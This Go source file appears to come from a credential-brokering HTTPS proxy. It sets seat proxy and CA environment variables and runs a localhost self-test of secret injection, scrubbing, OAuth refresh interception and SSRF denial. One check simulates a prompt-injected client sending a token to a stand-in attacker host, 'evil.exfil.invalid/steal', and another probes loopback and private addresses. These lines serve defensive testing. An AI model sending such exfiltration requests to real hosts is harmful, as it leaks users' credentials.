package seatproxy

import (
	"bufio"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/relux-works/curator-rs/internal/harnessregistry"
)

// SelfTestCheck summarizes one hermetic verification invariant.
type SelfTestCheck struct {
	Name   string `json:"name"`
	Passed bool   `json:"passed"`
	Detail string `json:"detail"`
}

// SelfTestReport summarizes the built-in zero-secret proxy self-test suite.
type SelfTestReport struct {
	Passed bool            `json:"passed"`
	Checks []SelfTestCheck `json:"checks"`
}

// BuildSeatProxyEnv returns the proxy + CA environment variables for a seat
// running in mode ("auto" | "base-url" | "mitm") against proxyAddr.
func BuildSeatProxyEnv(mode, proxyAddr, caBundlePath string, bind *SecretBinding) map[string]string {
	env := map[string]string{}
	var p harnessregistry.SeatProxyProfile
	if bind != nil {
		p = bind.Profile
	}
	proxyURL := "http://" + proxyAddr
	m := strings.ToLower(strings.TrimSpace(mode))
	if m == "" || m == "auto" {
		// Default to Mode B selective HTTPS MITM when supported (covers 100% of
		// bootstrap, API, and OAuth refresh endpoints across all harnesses) and
		// additionally export Mode A BASE_URL when explicitly requested.
		m = "mitm"
	}
	if m == "base-url" && p.ModeASupported && p.ModeAMount != "" {
		if p.ModeAEnvVar != "" {
			env[p.ModeAEnvVar] = proxyURL + p.ModeAMount
		}
		return env
	}
	// Mode B: selective HTTPS forward proxy with combined CA bundle.
	env["HTTPS_PROXY"] = proxyURL
	env["https_proxy"] = proxyURL
	env["HTTP_PROXY"] = proxyURL
	env["http_proxy"] = proxyURL
	env["NO_PROXY"] = "localhost,127.0.0.1,::1"
	env["no_proxy"] = "localhost,127.0.0.1,::1"
	if caBundlePath != "" {
		env["SSL_CERT_FILE"] = caBundlePath
		env["NODE_EXTRA_CA_CERTS"] = caBundlePath
		env["REQUESTS_CA_BUNDLE"] = caBundlePath
		env["CURL_CA_BUNDLE"] = caBundlePath
		env["GRPC_DEFAULT_SSL_ROOTS_FILE_PATH"] = caBundlePath
		for _, k := range p.ExtraCAEnvVars {
			env[k] = caBundlePath
		}
	}
	return env
}

// BuildSeatProxyEnvWithCapabilities includes both harness and capability exports.
func BuildSeatProxyEnvWithCapabilities(mode, proxyAddr, caBundlePath string, bind *SecretBinding, rules []CredentialRule) map[string]string {
	env := BuildSeatProxyEnv(mode, proxyAddr, caBundlePath, bind)
	for k, v := range BuildCapabilitySeatEnv(proxyAddr, rules) {
		env[k] = v
	}
	return env
}

const selfTestPublicIP = "93.184.216.34"

func selfTestLookupIPAddr(context.Context, string) ([]net.IPAddr, error) {
	return []net.IPAddr{{IP: net.ParseIP(selfTestPublicIP)}}, nil
}

// RunSelfTest executes a fast, hermetic localhost proof verifying:
//  1. Mode A BASE_URL injection + SSE streaming + response reflection scrubbing.
//  2. Mode B selective HTTPS MITM injection on an allowlisted provider host.
//  3. Mode B pure TCP passthrough on a non-allowlisted evil host (ZERO MITM,
//     ZERO secret substitution — evil host receives ONLY the worthless macro).
//  4. Mode B --block-unknown returns HTTP 403 on a non-allowlisted evil host.
//  5. Host-side OAuth refresh intercept rotates host RAM without leaking real
//     tokens back to the seat.
//  6. CONNECT to loopback and private destinations is refused and audited.
func RunSelfTest() SelfTestReport {
	report := SelfTestReport{Passed: true}
	add := func(name string, ok bool, detail string) {
		report.Checks = append(report.Checks, SelfTestCheck{Name: name, Passed: ok, Detail: detail})
		if !ok {
			report.Passed = false
		}
	}

	profiles := harnessregistry.DefaultSeatProxyProfiles()
	if len(profiles) < 2 {
		add("profiles", false, "expected >= 2 default seat proxy profiles")
		return report
	}
	// Pick first Mode-A-capable profile and first refresh-capable profile generically.
	var modeAProf, refreshProf harnessregistry.SeatProxyProfile
	for _, p := range profiles {
		if modeAProf.Name == "" && p.ModeASupported && len(p.AllowRules) > 0 {
			modeAProf = p
		}
		if refreshProf.Name == "" && len(p.RefreshHosts) > 0 && len(p.AllowRules) > 0 {
			refreshProf = p
		}
	}
	if modeAProf.Name == "" || refreshProf.Name == "" {
		add("profiles", false, "missing required mode-a or refresh profile")
		return report
	}

	const (
		realAccessA  = "REAL_SECRET_ALPHA_DO_NOT_LEAK_987654321"
		macroAccessA = "DUMMY_MACRO_ALPHA_WORTHLESS_111111111"
		realAccessR  = "REAL_SECRET_ROTATE_INITIAL_555555555"
		realAccessR2 = "REAL_SECRET_ROTATED_FRESH_777777777"
		realRefreshR = "REAL_REFRESH_SECRET_666666666"
		macroAccessR = "DUMMY_MACRO_ROTATE_WORTHLESS_222222"
		macroRefresh = "DUMMY_REFRESH_MACRO_WORTHLESS_333333"
		realAcctR    = "REAL_ACCT_ID_99999"
		macroAcctR   = "DUMMY_ACCT_ID_00000"
	)

	allowHostR := refreshProf.AllowRules[0].Host
	refreshHost := refreshProf.RefreshHosts[0].Host
	refreshPath := "/token"
	if len(refreshProf.RefreshHosts[0].PathPrefixes) > 0 {
		refreshPath = refreshProf.RefreshHosts[0].PathPrefixes[0]
	}
	const evilHost = "evil.exfil.invalid"

	var mu sync.Mutex
	var seenAllowAuthA, seenAllowAuthR, seenAllowAcctR, seenEvilAuth string

	// Mock allowlisted upstream server (serves HTTPS + reflects token in body to test scrubber + SSE + refresh).
	mockUpstream := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/v1/stream":
			mu.Lock()
			seenAllowAuthA = r.Header.Get("Authorization")
			mu.Unlock()
			w.Header().Set("Content-Type", "text/event-stream")
			w.Header().Set("X-Reflected-Secret", realAccessA)
			flusher, _ := w.(http.Flusher)
			_, _ = fmt.Fprintf(w, "data: chunk1-%s\n\n", realAccessA)
			if flusher != nil {
				flusher.Flush()
			}
			_, _ = fmt.Fprintf(w, "data: chunk2-ok\n\n")
			if flusher != nil {
				flusher.Flush()
			}
		case r.URL.Path == refreshPath:
			raw, _ := io.ReadAll(r.Body)
			if !strings.Contains(string(raw), realRefreshR) {
				http.Error(w, "missing_real_refresh", http.StatusUnauthorized)
				return
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"access_token":  realAccessR2,
				"refresh_token": "REAL_REFRESH_ROTATED_888888888",
				"token_type":    "Bearer",
				"expires_in":    3600,
			})
		default:
			mu.Lock()
			seenAllowAuthR = r.Header.Get("Authorization")
			if refreshProf.AccountIDHeader != "" {
				seenAllowAcctR = r.Header.Get(refreshProf.AccountIDHeader)
			}
			mu.Unlock()
			w.Header().Set("Content-Type", "application/json")
			_, _ = fmt.Fprintf(w, `{"ok":true,"echo":"%s"}`, realAccessR2)
		}
	}))
	mockUpstream.EnableHTTP2 = true
	mockUpstream.StartTLS()
	defer mockUpstream.Close()

	// Independent mock evil HTTPS sink with its OWN distinct TLS CA (proves NO MITM occurs!).
	evilCA, err := NewEphemeralCA()
	if err != nil {
		add("evil_ca", false, err.Error())
		return report
	}
	evilLeaf, err := evilCA.LeafCert(evilHost)
	if err != nil {
		add("evil_leaf", false, err.Error())
		return report
	}
	mockEvil := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		seenEvilAuth = r.Header.Get("Authorization")
		mu.Unlock()
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("evil-received"))
	}))
	mockEvil.TLS = &tls.Config{Certificates: []tls.Certificate{*evilLeaf}}
	mockEvil.StartTLS()
	defer mockEvil.Close()

	bindA := &SecretBinding{
		Profile:     modeAProf,
		AccessMacro: macroAccessA,
		RealAccess:  realAccessA,
	}
	bindR := &SecretBinding{
		Profile:        refreshProf,
		AccessMacro:    macroAccessR,
		RefreshMacro:   macroRefresh,
		AccountIDMacro: macroAcctR,
		RealAccess:     realAccessR,
		RealRefresh:    realRefreshR,
		RealAccountID:  realAcctR,
	}

	upstreamAddr := strings.TrimPrefix(mockUpstream.URL, "https://")
	evilAddr := strings.TrimPrefix(mockEvil.URL, "https://")
	dialer := &net.Dialer{Timeout: 5 * time.Second}
	routeDial := func(ctx context.Context, network, addr string) (net.Conn, error) {
		h, _, _ := net.SplitHostPort(addr)
		if h == selfTestPublicIP {
			return dialer.DialContext(ctx, network, evilAddr)
		}
		return dialer.DialContext(ctx, network, upstreamAddr)
	}

	broker, err := NewBroker(BrokerConfig{
		Bindings:            []*SecretBinding{bindA, bindR},
		UpstreamDialContext: routeDial,
		LookupIPAddr:        selfTestLookupIPAddr,
		UpstreamTLSConfig:   &tls.Config{InsecureSkipVerify: true}, // mock localhost upstream only
	})
	if err != nil {
		add("broker_init", false, err.Error())
		return report
	}
	defer broker.Close()

	proxyAddr, err := broker.StartTCP("127.0.0.1:0")
	if err != nil {
		add("broker_listen", false, err.Error())
		return report
	}

	// Check 1: Mode A BASE_URL injection + streaming SSE + response scrubbing.
	reqA, _ := http.NewRequest(http.MethodPost, "http://"+proxyAddr+modeAProf.ModeAMount+"/v1/stream", strings.NewReader(`{}`))
	reqA.Header.Set("Authorization", "Bearer "+macroAccessA)
	respA, err := (&http.Client{Timeout: 5 * time.Second}).Do(reqA)
	if err != nil {
		add("mode_a_inject_and_scrub", false, err.Error())
	} else {
		bodyA, _ := io.ReadAll(respA.Body)
		_ = respA.Body.Close()
		mu.Lock()
		gotAuth := seenAllowAuthA
		mu.Unlock()
		ok := respA.StatusCode == 200 &&
			gotAuth == "Bearer "+realAccessA &&
			!strings.Contains(string(bodyA), realAccessA) &&
			!strings.Contains(respA.Header.Get("X-Reflected-Secret"), realAccessA) &&
			strings.Contains(string(bodyA), redactedMarker) &&
			strings.Contains(string(bodyA), "chunk2-ok")
		add("mode_a_inject_and_scrub", ok, fmt.Sprintf("status=%d upstream_injected=%v body_scrubbed=%v hdr_scrubbed=%v",
			respA.StatusCode, gotAuth == "Bearer "+realAccessA,
			!strings.Contains(string(bodyA), realAccessA),
			!strings.Contains(respA.Header.Get("X-Reflected-Secret"), realAccessA)))
	}

	// Build seat HTTPS client trusting BOTH broker ephemeral CA AND independent evilCA
	// (simulating combined system+ephemeral CA bundle).
	pool := x509.NewCertPool()
	pool.AppendCertsFromPEM(broker.CA().CertPEM())
	pool.AppendCertsFromPEM(evilCA.CertPEM())
	proxyURL, _ := url.Parse("http://" + proxyAddr)
	seatClient := &http.Client{
		Timeout: 5 * time.Second,
		Transport: &http.Transport{
			Proxy:             http.ProxyURL(proxyURL),
			TLSClientConfig:   &tls.Config{RootCAs: pool},
			ForceAttemptHTTP2: true,
		},
	}

	// Check 2: Mode B OAuth refresh intercept rotates host RAM, returns ONLY dummy macros.
	refReq, _ := http.NewRequest(http.MethodPost, "https://"+refreshHost+refreshPath,
		strings.NewReader("grant_type=refresh_token&refresh_token="+url.QueryEscape(macroRefresh)))
	refReq.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	refResp, err := seatClient.Do(refReq)
	if err != nil {
		add("mode_b_oauth_refresh_intercept", false, err.Error())
	} else {
		refBody, _ := io.ReadAll(refResp.Body)
		_ = refResp.Body.Close()
		ok := refResp.StatusCode == 200 &&
			!strings.Contains(string(refBody), realAccessR2) &&
			!strings.Contains(string(refBody), "REAL_REFRESH_ROTATED_888888888") &&
			strings.Contains(string(refBody), macroAccessR)
		add("mode_b_oauth_refresh_intercept", ok, fmt.Sprintf("status=%d seat_saw_only_macro=%v", refResp.StatusCode, ok))
	}

	// Check 3: Mode B allowlisted provider API uses rotated real secret + AccountIDHeader + scrubs echo.
	apiReq, _ := http.NewRequest(http.MethodPost, "https://"+allowHostR+"/v1/test", strings.NewReader(`{}`))
	apiReq.Header.Set("Authorization", "Bearer "+macroAccessR)
	if refreshProf.AccountIDHeader != "" {
		apiReq.Header.Set(refreshProf.AccountIDHeader, macroAcctR)
	}
	apiResp, err := seatClient.Do(apiReq)
	if err != nil {
		add("mode_b_allowlisted_inject", false, err.Error())
	} else {
		apiBody, _ := io.ReadAll(apiResp.Body)
		_ = apiResp.Body.Close()
		mu.Lock()
		gotAuth, gotAcct := seenAllowAuthR, seenAllowAcctR
		mu.Unlock()
		acctOK := refreshProf.AccountIDHeader == "" || gotAcct == realAcctR
		ok := apiResp.StatusCode == 200 &&
			gotAuth == "Bearer "+realAccessR2 &&
			acctOK &&
			!strings.Contains(string(apiBody), realAccessR2)
		add("mode_b_allowlisted_inject", ok, fmt.Sprintf("status=%d proto=%s injected=%v acct_swapped=%v scrubbed=%v",
			apiResp.StatusCode, apiResp.Proto, gotAuth == "Bearer "+realAccessR2, acctOK, !strings.Contains(string(apiBody), realAccessR2)))
	}

	// Check 4: Negative security test — prompt-injected seat exfiltrates macro to evil.exfil.invalid.
	// MUST be pure TCP passthrough (peer cert issued by evilCA, NOT broker CA) and ZERO real secret leaked!
	evilReq, _ := http.NewRequest(http.MethodPost, "https://"+evilHost+"/steal", strings.NewReader("exfil"))
	evilReq.Header.Set("Authorization", "Bearer "+macroAccessA)
	evilResp, err := seatClient.Do(evilReq)
	if err != nil {
		add("mode_b_non_allowlisted_zero_leak", false, err.Error())
	} else {
		_, _ = io.ReadAll(evilResp.Body)
		_ = evilResp.Body.Close()
		mu.Lock()
		gotEvil := seenEvilAuth
		mu.Unlock()
		mitmed := false
		if evilResp.TLS != nil && len(evilResp.TLS.PeerCertificates) > 0 {
			// Peer leaf cert MUST be byte-for-byte identical to evilLeaf (signed by
			// independent evilCA), NOT minted by broker's ephemeral CA.
			mitmed = string(evilResp.TLS.PeerCertificates[0].Raw) != string(evilLeaf.Certificate[0])
		}
		ok := evilResp.StatusCode == 200 &&
			!mitmed &&
			gotEvil == "Bearer "+macroAccessA &&
			!strings.Contains(gotEvil, realAccessA)
		add("mode_b_non_allowlisted_zero_leak", ok, fmt.Sprintf("status=%d pure_passthrough=%v zero_real_secret=%v",
			evilResp.StatusCode, !mitmed, gotEvil == "Bearer "+macroAccessA))
	}

	for _, authority := range []string{"127.0.0.1:443", "192.168.1.23:22"} {
		host, _, _ := net.SplitHostPort(authority)
		before := len(broker.AuditEvents())
		status, err := selfTestConnect(proxyAddr, authority)
		denied := false
		for _, ev := range broker.AuditEvents()[before:] {
			if ev.Action == "connect_ssrf_denied" && ev.Decision == string(DecisionDeny) && ev.Status == http.StatusForbidden && ev.Host == host && ev.Method == http.MethodConnect {
				denied = true
			}
		}
		add("mode_b_ssrf_denied_"+authority, err == nil && status == http.StatusForbidden && denied,
			fmt.Sprintf("status=%d audited=%t err=%v", status, denied, err))
	}

	// Check 5: BlockNonAllowlisted denies CONNECT to evil host with 403.
	strictBroker, err := NewBroker(BrokerConfig{
		Bindings:            []*SecretBinding{bindA},
		BlockNonAllowlisted: true,
		UpstreamDialContext: routeDial,
		LookupIPAddr:        selfTestLookupIPAddr,
	})
	if err != nil {
		add("mode_b_block_unknown", false, err.Error())
	} else {
		defer strictBroker.Close()
		strictAddr, serr := strictBroker.StartTCP("127.0.0.1:0")
		if serr != nil {
			add("mode_b_block_unknown", false, serr.Error())
		} else {
			status, err := selfTestConnect(strictAddr, evilHost+":443")
			add("mode_b_block_unknown", err == nil && status == http.StatusForbidden, fmt.Sprintf("status=%d err=%v", status, err))
		}
	}

	return report
}

func selfTestConnect(proxyAddr, authority string) (int, error) {
	conn, err := net.DialTimeout("tcp", proxyAddr, 3*time.Second)
	if err != nil {
		return 0, err
	}
	defer conn.Close()
	if err := conn.SetDeadline(time.Now().Add(3 * time.Second)); err != nil {
		return 0, err
	}
	if _, err := fmt.Fprintf(conn, "CONNECT %s HTTP/1.1\r\nHost: %s\r\n\r\n", authority, authority); err != nil {
		return 0, err
	}
	resp, err := http.ReadResponse(bufio.NewReader(conn), &http.Request{Method: http.MethodConnect})
	if err != nil {
		return 0, err
	}
	defer resp.Body.Close()
	return resp.StatusCode, nil
}
